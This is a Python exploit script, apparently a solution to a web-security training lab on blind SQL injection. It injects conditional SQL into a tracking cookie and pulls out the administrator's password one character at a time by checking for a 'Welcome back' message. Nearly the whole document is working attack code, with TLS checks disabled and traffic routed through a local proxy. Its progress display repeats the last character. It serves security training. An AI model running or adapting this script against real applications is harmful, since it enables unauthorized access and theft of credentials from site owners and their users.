# Blind SQL injection with conditional responses

# This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

# The results of the SQL query are not returned, and no error messages are displayed. But the application includes a Welcome back message in the page if the query returns any rows.

# The database contains a different table called users, with columns called username and password. You need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.

# To solve the lab, log in as the administrator user.

# python BlindInjection-1.py "url" "tracking_id" "session_cookie"


import sys
import requests
import urllib3
import urllib.parse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def sqli_password(url, tracking_id, session_cookie):
    password_extracted = ""
    for i in range(1, 21):
        for j in range(32, 126):
            sqli_payload = (
                f"' AND (SELECT ASCII(SUBSTRING(password,{i},1)) "
                f"FROM users WHERE username='administrator')={j}--"
            )
            # Do NOT URL-encode the payload for cookie transport
            cookies = {
                'TrackingId': tracking_id + sqli_payload,
                'session': session_cookie
            }
            r = requests.get(url, cookies=cookies, verify=False, proxies=proxies)
            if "Welcome back" in r.text:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
                break
        else:
            print(f"\n[!] Could not find char at position {i}")
            break
    print()
    return password_extracted

def main():
    if len(sys.argv) != 4:
        print("Usage: %s <url> <tracking_id> <session_cookie>" % sys.argv[0])
        print("Example: %s https://LAB.web-security-academy.net/ ABC123 xyz789" % sys.argv[0])
        return

    url = sys.argv[1]
    tracking_id = sys.argv[2]
    session_cookie = sys.argv[3]

    print("(+) Retrieving administrator password...")
    pw = sqli_password(url, tracking_id, session_cookie)
    print(f"(+) Password: {pw}")

if __name__ == "__main__":
    main()
